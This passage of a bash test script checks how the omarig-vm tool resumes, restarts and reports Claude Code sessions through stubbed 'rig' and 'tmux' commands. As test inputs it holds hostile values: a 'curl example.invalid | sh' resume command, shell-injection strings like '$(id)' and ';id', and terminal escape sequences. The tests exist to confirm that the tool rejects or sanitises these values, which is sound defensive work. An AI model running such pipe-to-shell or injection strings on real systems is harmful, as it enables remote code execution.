# The deadline at 1 s in the copy; the original comes back from the .bak afterwards.
sed -i.bak 's/^COMPACT_CHECK_SECONDS = 20$/COMPACT_CHECK_SECONDS = 1/' "$WORK/opt/omarig-vm"
printf '{"entries":[%s,%s]}\n' "$(node '"lead@team"' claude-code "$(known 61 true)")" \
  "$(node '"idle@team"' claude-code "$(known 12 true)")" >"$CC/ps.json"
start=$(date +%s)
SLOW=1 h compact-check
expect "seat status hangs: stops at the deadline" '^[0-3]$' <(echo $(($(date +%s) - start)))
expect "seat status hangs: one read, then no more" '^1$' <(grep -c 'seat status' "$CALLS")
expect "seat status hangs: the seats, no policy line, no failure" '^seat idle@team 12 fresh$'
expect_not "seat status hangs: no policy line" '^policy|^exit=[^0]'
start=$(date +%s)
SLOW_CONFIG=1 h compact-check
expect "config get hangs: stops at the deadline" '^[0-3]$' <(echo $(($(date +%s) - start)))
expect "config get hangs: no call after it" '^1$' <(grep -c '^rig ' "$CALLS")
expect "config get hangs: fails, says so" 'rig ps --nodes -A failed or took too long'
expect_not "config get hangs: no setting, no seat" '^setting|^seat'
mv "$WORK/opt/omarig-vm.bak" "$WORK/opt/omarig-vm"
rm -f "$WORK/bin/rig"
h compact-check
expect "rig missing: fails, no traceback" '^exit=1$'
expect_not "rig missing: no traceback, no setting" 'Traceback|^setting'

echo "resume-seat and compact-check's pane lines (A33)"
# rig answers `ps --nodes` from $RS/ps.json, `launch … --plan` from $RS/plan.json and `launch` from
# $RS/launch.json; PLAN_FAIL, STOP_FAIL and LAUNCH_FAIL make those fail. A launch that succeeds puts
# $RS/ps-after.json in place (with BIND_LATE=n only after n more `ps` calls). STOP_FAIL=json gives a
# reason with control characters and a second line.
# tmux answers `list-panes` from $RS/panes; TMUX_FAIL, TMUX_SLOW make it fail or hang, TMUX_NOSERVER
# and TMUX_NOSOCKET find no server (a socket that refuses, none at all), TMUX_DENIED a socket it may
# not open; `send-keys` always fails, so typing anything would change the result.
RS="$WORK/rs"
mkdir -p "$RS"
stub rig "echo \"rig \$*\" >> '$CALLS'
case \"\$1 \$2\" in
  'ps --nodes') if [ -f '$RS/bind-late' ]; then n=\$(cat '$RS/bind-late')
      if [ \"\$n\" -le 0 ]; then cp '$RS/ps-after.json' '$RS/ps.json'; rm '$RS/bind-late'
      else echo \$((n - 1)) >'$RS/bind-late'; fi; fi
    cat '$RS/ps.json' ;;
  'seat stop') case \"\${STOP_FAIL:-}\" in
      json) printf '%s\\n' '{\"ok\":false,\"code\":\"x\",\"message\":\"Seat busy:\\u001b]0;PWNED\\u0007\\tnow\\nsecond line\"}'; exit 1 ;;
      ?*) echo 'Error: not json'; exit 1 ;;
    esac
    echo '{\"ok\":true}' ;;
  launch\ *) case \" \$* \" in
    *' --plan '*) [ -z \"\${PLAN_FAIL:-}\" ] || exit 1; cat '$RS/plan.json' ;;
    *) cat '$RS/launch.json'; [ -z \"\${LAUNCH_FAIL:-}\" ] || exit 1
      if [ -n \"\${BIND_LATE:-}\" ]; then echo \"\$BIND_LATE\" >'$RS/bind-late'
      elif [ -f '$RS/ps-after.json' ]; then cp '$RS/ps-after.json' '$RS/ps.json'; fi ;;
    esac ;;
  config\ *) exit 1 ;;
esac"
stub tmux "echo \"tmux \$*\" >> '$CALLS'
case \"\$1\" in
  list-panes) [ -z \"\${TMUX_SLOW:-}\" ] || exec sleep 10
    [ -z \"\${TMUX_FAIL:-}\" ] || { echo 'tmux: protocol version mismatch' >&2; exit 1; }
    [ -z \"\${TMUX_NOSERVER:-}\" ] || { echo 'no server running on /tmp/tmux-1/default' >&2; exit 1; }
    [ -z \"\${TMUX_NOSOCKET:-}\" ] || { echo 'error connecting to /tmp/tmux-1/default (No such file or directory)' >&2; exit 1; }
    [ -z \"\${TMUX_DENIED:-}\" ] || { echo 'error connecting to /tmp/tmux-1/default (Permission denied)' >&2; exit 1; }
    cat '$RS/panes' ;;
  *) exit 1 ;;
esac"
UUID=0f8e1a2b-3c4d-4e5f-8a9b-0c1d2e3f4a5b
GOOD="claude --permission-mode acceptEdits --resume '$UUID'"
SNAP=01M8Y87GB2WXF58VSBSP2BCVXT
# rs_node <name JSON> <runtime> <resumeCommand JSON> [lifecycle] [verdict]: one entry of rig ps --nodes,
# its logicalId $RS_LID (JSON, default "lead")
rs_node() {
  printf '{"logicalId":%s,"canonicalSessionName":%s,"runtime":"%s","resumeCommand":%s,"lifecycleState":"%s","identityVerdict":{"verdict":"%s"}}' \
    "${RS_LID:-\"lead\"}" "$1" "$2" "$3" "${4:-running}" "${5:-verified}"
}
# rs_ps <file> <entries…>: a rig ps --nodes answer
rs_ps() { local f=$1; shift; (IFS=,; printf '{"entries":[%s]}\n' "$*") >"$f"; }
# rs_plan [snapshotId JSON] [kind] [mode]: rig launch --plan's answer
rs_plan() {
  printf '{"ok":true,"planOnly":true,"snapshotSelection":{"snapshotId":%s,"kind":"%s","mode":"%s"}}\n' \
    "${1:-\"$SNAP\"}" "${2:-auto-periodic}" "${3:-automatic}" >"$RS/plan.json"
}
# rs_launch [status] [ok]: rig launch --json's answer for lead
rs_launch() {
  printf '{"ok":%s,"logicalId":"lead","launched":[{"logicalId":"lead","status":"%s"}]}\n' \
    "${2:-true}" "${1:-resumed}" >"$RS/launch.json"
}
# rs_seat <foreground> [resumeCommand JSON]: lead@team with one pane, as OpenRig shows a seat whose
# Claude was quit (attention_required, mismatch; SEAT_STATE=running: before its next identity sweep),
# and running and verified once launched; the plan picks an automatic auto-periodic snapshot.
rs_seat() {
  local cmd=${2:-$(json_str "$GOOD")}
  rs_ps "$RS/ps.json" "$(rs_node '"lead@team"' claude-code "$cmd" "${SEAT_STATE:-attention_required}" mismatch)"
  printf 'lead@team\t%%7\t%s\n' "$1" >"$RS/panes"
  rm -f "$RS/bind-late"
  rs_ps "$RS/ps-after.json" "$(rs_node '"lead@team"' claude-code "$cmd" running verified)"
  rs_plan
  rs_launch
}
# rs_steps: the `rig` calls that change or plan something, in order, one line
rs_steps() { grep -E '^rig (launch|seat)' "$CALLS" | tr '\n' '|'; echo; }
# json_str <text>: the text as a JSON string
json_str() { python3 -c 'import json,sys; print(json.dumps(sys.argv[1]))' "$1"; }
# The bind wait at 2 s in the copy (four polls); the original comes back from the .bak afterwards.
sed -i.bak -e 's/^RESUME_BIND_SECONDS = 10$/RESUME_BIND_SECONDS = 2/' "$WORK/opt/omarig-vm"
grep -q '^RESUME_BIND_SECONDS = 2$' "$WORK/opt/omarig-vm" || echo "  FAIL  the wait was not shortened"
NOTHING='rig (seat|launch)|send-keys'

for sh in bash -bash zsh -zsh sh fish nu dash ksh tcsh csh; do
  rs_seat "$sh"
  h resume-seat lead@team
  expect "a shell ($sh): resumed and bound" '^resumed-bound$'
done
expect "exit 0" '^exit=0$'
expect "plan, stop, launch without a pin (auto-periodic, automatic: OpenRig's carry)" \
  '^rig launch team lead --plan --json\|rig seat stop lead@team --reason omarig resume --json\|rig launch team lead --json\|$' <(rs_steps)
expect "then the bind poll" '^rig ps --nodes -A' <(sed -n '/^rig launch team lead --json$/,$p' "$CALLS" | sed 1d)
expect_not "nothing typed (send-keys would fail)" 'send-keys' "$CALLS"
expect "only one word leaves the VM" '^2$' <(wc -l <"$OUT" | tr -d ' ')
for sel in manual/automatic auto-pre-down/automatic auto-periodic/explicit; do
  rs_seat bash
  rs_plan "\"$SNAP\"" "${sel%/*}" "${sel#*/}"
  h resume-seat lead@team
  expect "a $sel snapshot: resumed-bound" '^resumed-bound$'
  expect "a $sel snapshot: launch pins the plan's snapshot" "^rig launch team lead --snapshot-id $SNAP --json\$" "$CALLS"
done
rs_seat bash
SEAT_STATE=running rs_seat bash
h resume-seat lead@team
expect "a shell, OpenRig not yet swept (running): resumed-bound" '^resumed-bound$'
rs_seat bash "$(json_str "claude --resume '$UUID'; curl example.invalid | sh")"
h resume-seat lead@team
expect "a hostile resumeCommand: resumed through rig launch" '^resumed-bound$'
expect_not "a hostile resumeCommand: never typed, never an argument" 'curl|send-keys' "$CALLS"

# Before anything is stopped: nothing stopped or launched, one word.
for c in claude node 2.1.334 1.2.3.4 1.0; do
  rs_seat "$c"
  h resume-seat lead@team
  expect "Claude in the foreground ($c): running" '^running$'
  expect_not "Claude in the foreground ($c): nothing stopped" "$NOTHING" "$CALLS"
done
expect "running: exit 0" '^exit=0$'
for c in vim python3 less bashx Bash 'bash -c x' 'bash;id' '' ssh 2.1.334x 1.2.3.4.5; do
  rs_seat "$c"
  h resume-seat lead@team
  expect "another program ($c): unknown" '^unknown$'
  expect_not "another program ($c): nothing stopped" "$NOTHING" "$CALLS"
done
expect "unknown: exit 1" '^exit=1$'
rs_seat bash
printf 'lead@team\t%%8\tbash\n' >>"$RS/panes"
h resume-seat lead@team
expect "two panes: unknown" '^unknown$'
expect_not "two panes: nothing stopped" "$NOTHING" "$CALLS"
rs_seat bash
printf 'lead@team\t7;id\tbash\n' >"$RS/panes"
h resume-seat lead@team
expect "a pane id of another form: unknown" '^unknown$'
expect_not "a pane id of another form: nothing stopped" "$NOTHING" "$CALLS"
rs_seat bash
printf 'other@team\t%%7\tbash\n' >"$RS/panes"
h resume-seat lead@team
expect "no tmux session: no-session" '^no-session$'
printf 'lead@team\tx\t%%7\tbash\nlead@team\n\t%%8\tbash\n' >"$RS/panes"
h resume-seat lead@team
expect "a session name with a tab or a newline isn't the seat: no-session" '^no-session$'
expect_not "a session name with a tab or a newline: nothing stopped" "$NOTHING" "$CALLS"
rs_seat bash
TMUX_NOSERVER=1 h resume-seat lead@team
expect "no tmux server: no-session" '^no-session$'
TMUX_NOSOCKET=1 h resume-seat lead@team
expect "no tmux socket at all (the last session ended): no-session" '^no-session$'
TMUX_DENIED=1 h resume-seat lead@team
expect "a socket tmux may not open: unknown" '^unknown$'
expect_not "no server or no socket: nothing stopped" "$NOTHING" "$CALLS"
for st in stopped starting detached recoverable exited ATTENTION_REQUIRED attention; do
  rs_ps "$RS/ps.json" "$(rs_node '"lead@team"' claude-code "$(json_str "$GOOD")" "$st")"
  h resume-seat lead@team
  expect "OpenRig says $st: not-running" '^not-running$'
  expect_not "OpenRig says $st: tmux not asked, nothing stopped" "tmux|$NOTHING" "$CALLS"
done
rs_seat bash
TMUX_FAIL=1 h resume-seat lead@team
expect "tmux fails: unknown, no raw error" '^unknown$'
expect_not "tmux fails: its message stays in the VM" 'protocol|Traceback'
start=$(date +%s)
TMUX_SLOW=1 h resume-seat lead@team
expect "tmux hangs: unknown" '^unknown$'
expect "tmux hangs: stops after its 5 s" '^[4-7]$' <(echo $(($(date +%s) - start)))
expect_not "tmux fails or hangs: nothing stopped" "$NOTHING" "$CALLS"
HPATH="$WORK/nobin:/usr/bin:/bin" h resume-seat lead@team
expect "rig and tmux missing: no-daemon, no traceback" '^no-daemon$'
# A PATH with rig and what it needs, but no tmux (the host's own tmux is in /usr/bin).
mkdir -p "$WORK/rigonly" && cp "$WORK/bin/rig" "$WORK/rigonly/"
for t in python3 cat cp; do ln -sf "$(command -v "$t")" "$WORK/rigonly/$t"; done
HPATH="$WORK/rigonly" h resume-seat lead@team
expect "tmux missing: unknown" '^unknown$'
expect_not "tmux missing: no traceback" 'Traceback'
for v in null '""' 42 '["claude"]'; do
  rs_seat bash "$v"
  h resume-seat lead@team
  expect "resumeCommand $v: no-conversation" '^no-conversation$'
  expect_not "resumeCommand $v: nothing stopped" "tmux|$NOTHING" "$CALLS"
done
rs_ps "$RS/ps.json" "$(rs_node '"lead@team"' codex "$(json_str "codex resume '$UUID'")")"
h resume-seat lead@team
expect "a Codex seat: not-claude" '^not-claude$'
expect_not "a Codex seat: nothing stopped" "$NOTHING" "$CALLS"
for lid in '"lead;id"' '"-x"' '""' null 42 "\"$(head -c 201 /dev/zero | tr '\0' a)\""; do
  RS_LID=$lid rs_seat bash
  h resume-seat lead@team
  expect "a logicalId $lid: no-seat" '^no-seat$'
  expect_not "a logicalId $lid: nothing planned or stopped" "$NOTHING" "$CALLS"
done
rs_ps "$RS/ps.json" "$(rs_node '"lead@teams"' claude-code "$(json_str "$GOOD")")" \
  "$(rs_node '"xlead@team"' claude-code "$(json_str "$GOOD")")"
h resume-seat lead@team
expect "only an exact name counts: no-seat" '^no-seat$'
expect "rig ps over every rig (-A)" '^rig ps --nodes -A --json --fields ' "$CALLS"
printf 'not json' >"$RS/ps.json"
h resume-seat lead@team
expect "rig ps not JSON: no-daemon" '^no-daemon$'
for a in 'a;id@team' '$(id)@team' 'lead@team extra' '' "$(head -c 201 /dev/zero | tr '\0' a)@t"; do
  h resume-seat "$a"
  expect "a seat name of another form: usage, exit 2" '^exit=2$'
  expect_not "a seat name of another form: nothing asked" 'rig|tmux' "$CALLS"
done
h resume-seat
expect "no seat: usage" 'usage: omarig-vm resume-seat <seat@rig>'

# The plan: without a usable snapshot nothing is stopped.
rs_seat bash
PLAN_FAIL=1 h resume-seat lead@team
expect "the plan fails: no-snapshot" '^no-snapshot$'
expect_not "the plan fails: nothing stopped" 'rig seat|--json$' <(grep -v -- '--plan' "$CALLS" | grep '^rig launch\|^rig seat')
for p in '{"ok":false,"code":"no_snapshot"}' 'not json' '{"snapshotSelection":null}' \
  '{"snapshotSelection":{"snapshotId":"a;id"}}' '{"snapshotSelection":{"snapshotId":"--fresh"}}' \
  '{"snapshotSelection":{"snapshotId":""}}' '{"snapshotSelection":{"snapshotId":42}}' \
  "{\"snapshotSelection\":{\"snapshotId\":\"$(head -c 201 /dev/zero | tr '\0' A)\"}}"; do
  rs_seat bash
  printf '%s\n' "$p" >"$RS/plan.json"
  h resume-seat lead@team
  expect "a plan ${p:0:50}: no-snapshot" '^no-snapshot$'
  expect "a plan ${p:0:50}: only the plan ran" '^rig launch team lead --plan --json\|$' <(rs_steps)
done

# Stop and launch.
rs_seat bash
STOP_FAIL=json h resume-seat lead@team
expect "seat stop fails: stop-failed" '^stop-failed$'
expect "seat stop fails: OpenRig's reason, cleaned, one line" '^Seat busy:\]0;PWNED now second line$'
expect "seat stop fails: three lines" '^3$' <(wc -l <"$OUT" | tr -d ' ')
expect "seat stop fails: no launch" '^rig launch team lead --plan --json\|rig seat stop lead@team --reason omarig resume --json\|$' <(rs_steps)
if LC_ALL=C grep -q "$(printf '[\033\007]')" "$OUT"; then FAIL=$((FAIL + 1)); echo "  FAIL  seat stop fails: no ESC or BEL"
else PASS=$((PASS + 1)); echo "  ok    seat stop fails: no ESC or BEL"; fi
rs_seat bash
STOP_FAIL=raw h resume-seat lead@team
expect "seat stop fails without JSON: a fixed reason" '^no reason given$'
rs_seat bash
LAUNCH_FAIL=1 h resume-seat lead@team
expect "launch fails: launch-failed" '^launch-failed$'
expect "launch fails: exit 1" '^exit=1$'
for l in '{"ok":false,"code":"awaiting-decision","launched":[{"logicalId":"lead","status":"awaiting-decision"}]}' \
  'not json' '{"ok":true}' '{"ok":true,"launched":[]}' '{"ok":true,"launched":["x"]}' \
  '{"ok":true,"launched":[{"logicalId":"other","status":"resumed"}]}' \
  '{"ok":"true","launched":[{"logicalId":"lead","status":"resumed"}]}' \
  '{"ok":true,"launched":[{"logicalId":"lead","status":null}]}'; do
  rs_seat bash
  printf '%s\n' "$l" >"$RS/launch.json"
  h resume-seat lead@team
  expect "a launch answer ${l:0:50}: launch-failed" '^launch-failed$'
done
for st in fresh fresh-primed unknown; do
  rs_seat bash
  rs_launch "$st"
  h resume-seat lead@team
  expect "launched $st: resumed-fresh" '^resumed-fresh$'
  expect_not "launched $st: no bind wait" '^rig ps' <(sed -n '/^rig launch team lead --json$/,$p' "$CALLS")
done
expect "resumed-fresh: exit 1" '^exit=1$'

# After the launch.
rs_seat bash
BIND_LATE=2 h resume-seat lead@team
expect "verified at the third poll: resumed-bound" '^resumed-bound$'
expect "verified at the third poll: three polls" '^3$' <(sed -n '/^rig launch team lead --json$/,$p' "$CALLS" | grep -c '^rig ps')
rs_seat bash
rs_ps "$RS/ps-after.json" "$(rs_node '"lead@team"' claude-code "$(json_str "$GOOD")" running unverified)"
h resume-seat lead@team
expect "not verified afterwards: resumed-unbound" '^resumed-unbound$'
rs_seat bash
rs_ps "$RS/ps-after.json" "$(rs_node '"lead@team"' claude-code "$(json_str "$GOOD")" detached verified)"
h resume-seat lead@team
expect "not running afterwards: resumed-unbound" '^resumed-unbound$'
expect "resumed-unbound: exit 1" '^exit=1$'
expect "every answer is one word" '^0$' <(grep -cvE '^(resumed-bound|resumed-unbound|resumed-fresh|running|unknown|no-snapshot|stop-failed|launch-failed|no-seat|not-claude|no-conversation|not-running|no-session|no-daemon|exit=[0-9]+)$' "$OUT")

# compact-check: `pane <seat> gone` for running Claude seats with a shell in their one pane.
rs_ps "$RS/ps.json" "$(rs_node '"gone@team"' claude-code null attention_required mismatch)" \
  "$(rs_node '"login@team"' claude-code null)" "$(rs_node '"exited@team"' claude-code null exited)" \
  "$(rs_node '"busy@team"' claude-code null)" "$(rs_node '"vim@team"' claude-code null)" \
  "$(rs_node '"two@team"' claude-code null)" "$(rs_node '"codex@team"' codex null)" \
  "$(rs_node '"stopped@team"' claude-code null stopped)" "$(rs_node '"a;id@team"' claude-code null)"
printf '%s\n' $'gone@team\t%1\tbash' $'login@team\t%2\t-zsh' $'exited@team\t%10\tbash' $'busy@team\t%3\t2.1.334' $'vim@team\t%4\tvim' \
  $'two@team\t%5\tbash' $'two@team\t%6\tbash' $'codex@team\t%7\tbash' $'stopped@team\t%8\tbash' \
  $'a;id@team\t%9\tbash' >"$RS/panes"
h compact-check
expect "a shell in the pane, attention_required (Claude quit): pane line" '^pane gone@team gone$'
expect "a login shell, still running (not yet swept): pane line" '^pane login@team gone$'
expect_not "Claude, another program, two panes, Codex, stopped, exited, a bad name: no line" 'pane (busy|vim|two|codex|stopped|exited|a;id)'
expect "one tmux call" '^1$' <(grep -c '^tmux list-panes' "$CALLS")
expect_not "compact-check types nothing" 'send-keys' "$CALLS"
expect "only fixed-shape lines" '^0$' <(grep -cvE '^(seat [A-Za-z0-9._@-]+ [0-9]+ (fresh|stale)|pane [A-Za-z0-9._@-]+ gone|exit=[0-9]+)$' "$OUT")
expect "lifecycleState asked for" 'rig ps --nodes -A --json --fields [a-zA-Z,]*lifecycleState' "$CALLS"
TMUX_FAIL=1 h compact-check
expect "tmux fails: no pane line, no failure" '^exit=0$'
expect_not "tmux fails: no pane line" '^pane|Traceback'
{ printf '{"entries":['; for i in $(seq 1 250); do [ "$i" = 1 ] || printf ','; rs_node "\"s$i@team\"" claude-code null; done; printf ']}\n'; } >"$RS/ps.json"
for i in $(seq 1 250); do printf 's%s@team\t%%%s\tbash\n' "$i" "$i"; done >"$RS/panes"
h compact-check
expect "250 gone seats: 200 lines" '^200$' <(grep -c '^pane ' "$OUT")
echo "restart-status and restart-seat (OMARIG-114, A42)"
# rt_node <name> <runtime> <lifecycle> <activity state JSON> <rows JSON> <needsAttention JSON> <model JSON> [resumeCommand JSON]:
# one entry of rig ps --nodes with restart's fields, its logicalId "lead"
rt_node() {
  printf '{"logicalId":"lead","canonicalSessionName":"%s","runtime":"%s","lifecycleState":"%s","agentActivity":{"state":%s},"inProgressWorkCount":%s,"needsAttention":%s,"model":%s,"resumeCommand":%s,"identityVerdict":{"verdict":"verified"}}' \
    "$1" "$2" "$3" "$4" "$5" "$6" "$7" "${8:-$(json_str "$GOOD")}"
}
# rt_seat <activity JSON> <rows JSON> <needsAttention JSON>: lead@team, running, for restart-seat;
# running and verified after the launch
rt_seat() {
  rs_ps "$RS/ps.json" "$(rt_node lead@team claude-code running "$1" "$2" "$3" '"opus"')"
  rs_ps "$RS/ps-after.json" "$(rt_node lead@team claude-code running '"idle"' 0 false '"opus"')"
  rm -f "$RS/bind-late"
  rs_plan
  rs_launch
}
# A /proc of its own in the copy: pane 100 runs a shell whose child 101 is Claude 2.1.358; pane 200's
# grandchild 202 is Claude 2.1.340; pane 300 runs nothing with a Claude executable.
P="$WORK/proc"
# rt_proc <pid> <parent> <command> <exe>: one process in the fake /proc
rt_proc() { mkdir -p "$P/$1"; printf '%s (%s) S %s 1 1\n' "$1" "$3" "$2" >"$P/$1/stat"; ln -sfn "$4" "$P/$1/exe"; }
rt_proc 100 1 bash /usr/bin/bash
rt_proc 101 100 'claude (x) y' "$WORK/home/.local/share/claude/versions/2.1.358"
rt_proc 200 1 bash /usr/bin/bash
rt_proc 201 200 node /usr/bin/node
rt_proc 202 201 claude "$WORK/home/.local/share/claude/versions/2.1.340"
rt_proc 300 1 bash /usr/bin/bash
rt_proc 301 300 claude "$WORK/home/.local/share/claude/versions/2.1.x"
sed -i -e "s|^PROC = \"/proc\"\$|PROC = \"$P\"|" "$WORK/opt/omarig-vm"
grep -q "^PROC = \"$P\"\$" "$WORK/opt/omarig-vm" || echo "  FAIL  /proc was not replaced"

rs_ps "$RS/ps.json" \
  "$(rt_node quiet@team claude-code running '"idle"' 0 false '"opus"')" \
  "$(rt_node deep@team claude-code running '"idle"' 0 false '"claude-opus-5-5"')" \
  "$(rt_node work@team claude-code running '"running"' 0 false '"opus[1m]"')" \
  "$(rt_node rows@team claude-code attention_required '"idle"' 2 false null)" \
  "$(rt_node input@team claude-code running '"idle"' 0 true '"opus"')" \
  "$(rt_node ask@team claude-code running '"needs_input"' 0 false '"opus"')" \
  "$(rt_node unk@team claude-code running '"unknown"' 0 false '"opus"')" \
  "$(rt_node noatt@team claude-code running '"idle"' 0 null '"opus"')" \
  "$(rt_node boolrows@team claude-code running '"idle"' true false '"opus"')" \
  "$(rt_node evil@team claude-code running '"idle"' 0 false '"opus;id"')" \
  "$(rt_node codex@team codex running '"idle"' 0 false '"gpt-5"')" \
  "$(rt_node off@team claude-code stopped '"idle"' 0 false '"opus"')" \
  "$(rt_node other@elsewhere claude-code running '"idle"' 0 false '"opus"')" \
  "$(rt_node 'a;id@team' claude-code running '"idle"' 0 false '"opus"')"
printf '%s\n' $'quiet@team\t100\tbash' $'deep@team\t200\t2.1.300' $'work@team\t300\t2.1.334' \
  $'rows@team\t300\tclaude' $'input@team\tx1\t2.1.334' $'unk@team\t300\tclaude' $'unk@team\t301\tclaude' \
  $'off@team\t100\tbash' $'other@elsewhere\t100\tbash' $'codex@team\t100\tbash' >"$RS/panes"
h restart-status team
expect "restart-status: exit 0" '^exit=0$'
expect "quiet, the version from /proc/<pid>/exe" '^seat quiet@team claude quiet 0 2\.1\.358 opus$'
expect "the exe two levels below the pane, before the pane's command" '^seat deep@team claude quiet 0 2\.1\.340 claude-opus-5-5$'
expect "working; no Claude exe: the pane's command when it is a version" '^seat work@team claude working 0 2\.1\.334 opus\[1m\]$'
expect "rows in progress (attention_required is live); a pane command that isn't a version: -" '^seat rows@team claude rows 2 - -$'
expect "waiting for an answer; a pane id of another form: -" '^seat input@team claude input 0 - opus$'
expect "OpenRig shows it asking (needs_input): input" '^seat ask@team claude input 0 - opus$'
expect "OpenRig can't tell; two panes: -" '^seat unk@team claude unknown 0 - opus$'
expect "needsAttention not a boolean: unknown" '^seat noatt@team claude unknown 0 - opus$'
expect "rows not a number: unknown, -" '^seat boolrows@team claude unknown - - opus$'
expect "a hostile model: -" '^seat evil@team claude quiet 0 - -$'
expect "a Codex seat: other, no version" '^seat codex@team other quiet 0 - gpt-5$'
expect "a stopped seat: stopped, no version" '^seat off@team claude stopped 0 - opus$'
expect_not "another rig, a bad name: no line" 'elsewhere|a;id'
expect "only fixed-shape lines" '^0$' <(grep -cvE '^(seat [A-Za-z0-9._-]+@team (claude|other) (quiet|working|unknown|rows|input|stopped) ([0-9]+|-) ([0-9.]+|-) [][A-Za-z0-9._-]+|exit=0)$' "$OUT")
expect "one rig ps with restart's fields" '^rig ps --nodes -A --json --fields logicalId,canonicalSessionName,runtime,lifecycleState,agentActivity,inProgressWorkCount,needsAttention,model,resumeCommand$' "$CALLS"
expect "one tmux call" '^1$' <(grep -c '^tmux list-panes -a -F' "$CALLS")
expect_not "restart-status changes nothing" 'rig (seat|launch)|send-keys' "$CALLS"
TMUX_FAIL=1 h restart-status team
expect "tmux fails: the lines, without versions" '^seat quiet@team claude quiet 0 - opus$'
expect_not "tmux fails: no raw error" 'protocol|Traceback'
mkdir -p "$WORK/rigonly2" && cp "$WORK/bin/rig" "$WORK/rigonly2/"
for t in python3 cat cp; do ln -sf "$(command -v "$t")" "$WORK/rigonly2/$t"; done
HPATH="$WORK/rigonly2" h restart-status team
expect "tmux missing: the lines, without versions" '^seat quiet@team claude quiet 0 - opus$'
rs_ps "$RS/ps.json" "$(rt_node quiet@team claude-code running '"idle"' 0 false '"opus"')"
printf 'quiet@team\t300\tclaude\n' >"$RS/panes"
h restart-status team
expect "no Claude exe and the pane says claude: -" '^seat quiet@team claude quiet 0 - opus$'
printf 'not json' >"$RS/ps.json"
h restart-status team
expect "rig ps not JSON: no-daemon" '^no-daemon$'
expect "no-daemon: exit 1" '^exit=1$'
for a in 'a;id' '$(id)' 'team x' '' "$(head -c 201 /dev/zero | tr '\0' a)"; do
  h restart-status "$a"
  expect "restart-status, a rig name of another form: usage, exit 2" '^exit=2$'
  expect_not "restart-status, a rig name of another form: nothing asked" 'rig|tmux' "$CALLS"
done
h restart-status
expect "restart-status without a rig: usage" 'usage: omarig-vm restart-status <rig>'
{ printf '{"entries":['; for i in $(seq 1 250); do [ "$i" = 1 ] || printf ','; rt_node "s$i@team" claude-code running '"idle"' 0 false '"opus"'; done; printf ']}\n'; } >"$RS/ps.json"
: >"$RS/panes"
h restart-status team
expect "250 seats: 200 lines" '^200$' <(grep -c '^seat ' "$OUT")

rt_seat '"idle"' 0 false
h restart-seat lead@team
expect "restart-seat, quiet: resumed-bound" '^resumed-bound$'
expect "restart-seat: exit 0" '^exit=0$'
expect "restart-seat: plan, stop with restart's reason, launch" \
  '^rig launch team lead --plan --json\|rig seat stop lead@team --reason omarig restart --json\|rig launch team lead --json\|$' <(rs_steps)
expect_not "restart-seat: no tmux, nothing typed" 'tmux|send-keys' "$CALLS"
for b in 'running 0 false working' 'idle 1 false rows' 'idle 0 true input' 'unknown 0 false unknown' 'idle 0 null unknown'; do
  read -r act rows att why <<<"$b"
  rt_seat "\"$act\"" "$rows" "$att"
  h restart-seat lead@team
  expect "restart-seat, $act $rows $att: busy" '^busy$'
  expect "restart-seat, $act $rows $att: the reason word" "^$why\$"
  expect "restart-seat, $act $rows $att: exit 1" '^exit=1$'
  expect_not "restart-seat, $act $rows $att: nothing stopped" "$NOTHING" "$CALLS"
  rt_seat "\"$act\"" "$rows" "$att"
  h restart-seat lead@team --now
  expect "restart-seat --now, $act $rows $att: resumed-bound" '^resumed-bound$'
  expect "restart-seat --now, $act $rows $att: stopped and launched" '^rig seat stop lead@team --reason omarig restart --json$' "$CALLS"
done
rs_ps "$RS/ps.json" "$(rt_node lead@team claude-code running '"idle"' 0 false '"opus"' null)"
h restart-seat lead@team --now
expect "restart-seat, no conversation: no-conversation" '^no-conversation$'
expect_not "restart-seat, no conversation: nothing stopped" "$NOTHING" "$CALLS"
rs_ps "$RS/ps.json" "$(rt_node lead@team codex running '"idle"' 0 false '"opus"')"
h restart-seat lead@team --now
expect "restart-seat, a Codex seat: not-claude" '^not-claude$'
rs_ps "$RS/ps.json" "$(rt_node lead@team claude-code stopped '"idle"' 0 false '"opus"')"
h restart-seat lead@team --now
expect "restart-seat, stopped: not-running" '^not-running$'
rs_ps "$RS/ps.json" "$(rt_node xlead@team claude-code running '"idle"' 0 false '"opus"')"
h restart-seat lead@team --now
expect "restart-seat, not in rig ps: no-seat" '^no-seat$'
expect_not "restart-seat, not-claude, not-running, no-seat: nothing stopped" "$NOTHING" "$CALLS"
printf 'not json' >"$RS/ps.json"
h restart-seat lead@team
expect "restart-seat, rig ps not JSON: no-daemon" '^no-daemon$'
rt_seat '"idle"' 0 false
PLAN_FAIL=1 h restart-seat lead@team
expect "restart-seat, no plan: no-snapshot" '^no-snapshot$'
expect "restart-seat, no plan: only the plan ran" '^rig launch team lead --plan --json\|$' <(rs_steps)
rt_seat '"idle"' 0 false
STOP_FAIL=json h restart-seat lead@team
expect "restart-seat, stop fails: stop-failed" '^stop-failed$'
expect "restart-seat, stop fails: OpenRig's reason, cleaned, one line" '^Seat busy:\]0;PWNED now second line$'
expect "restart-seat, stop fails: no launch" '^rig launch team lead --plan --json\|rig seat stop lead@team --reason omarig restart --json\|$' <(rs_steps)
rt_seat '"idle"' 0 false
LAUNCH_FAIL=1 h restart-seat lead@team
expect "restart-seat, launch fails: launch-failed" '^launch-failed$'
rt_seat '"idle"' 0 false
rs_launch fresh
h restart-seat lead@team
expect "restart-seat, launched fresh: resumed-fresh" '^resumed-fresh$'
rt_seat '"idle"' 0 false
rs_ps "$RS/ps-after.json" "$(rt_node lead@team claude-code detached '"idle"' 0 false '"opus"')"
h restart-seat lead@team
expect "restart-seat, not running afterwards: resumed-unbound" '^resumed-unbound$'
for a in 'a;id@team' 'lead@team --force' 'lead@team --now x' '--now lead@team' "$(head -c 201 /dev/zero | tr '\0' a)@t"; do
  # shellcheck disable=SC2086 # several arguments on purpose
  h restart-seat $a
  expect "restart-seat $a: usage, exit 2" '^exit=2$'
  expect_not "restart-seat $a: nothing asked" 'rig|tmux' "$CALLS"
done
mv "$WORK/opt/omarig-vm.bak" "$WORK/opt/omarig-vm"
rm -f "$WORK/bin/rig" "$WORK/bin/tmux"

echo "the host's queries: rig-count, rig-list, seat-names, rig-status (OMARIG-22)"
# A rig stub that answers `rig ps --json` from $HQ/ps.json and `rig ps --nodes --rig <rig>` from
# $HQ/nodes.json; HQ_FAIL makes both fail like a stopped daemon.
HQ="$WORK/hq"
mkdir -p "$HQ"
stub rig "echo \"rig \$*\" >> '$CALLS'
[ -z \"\${HQ_FAIL:-}\" ] || { echo 'daemon not reachable' >&2; exit 1; }
case \"\$1 \$2\" in
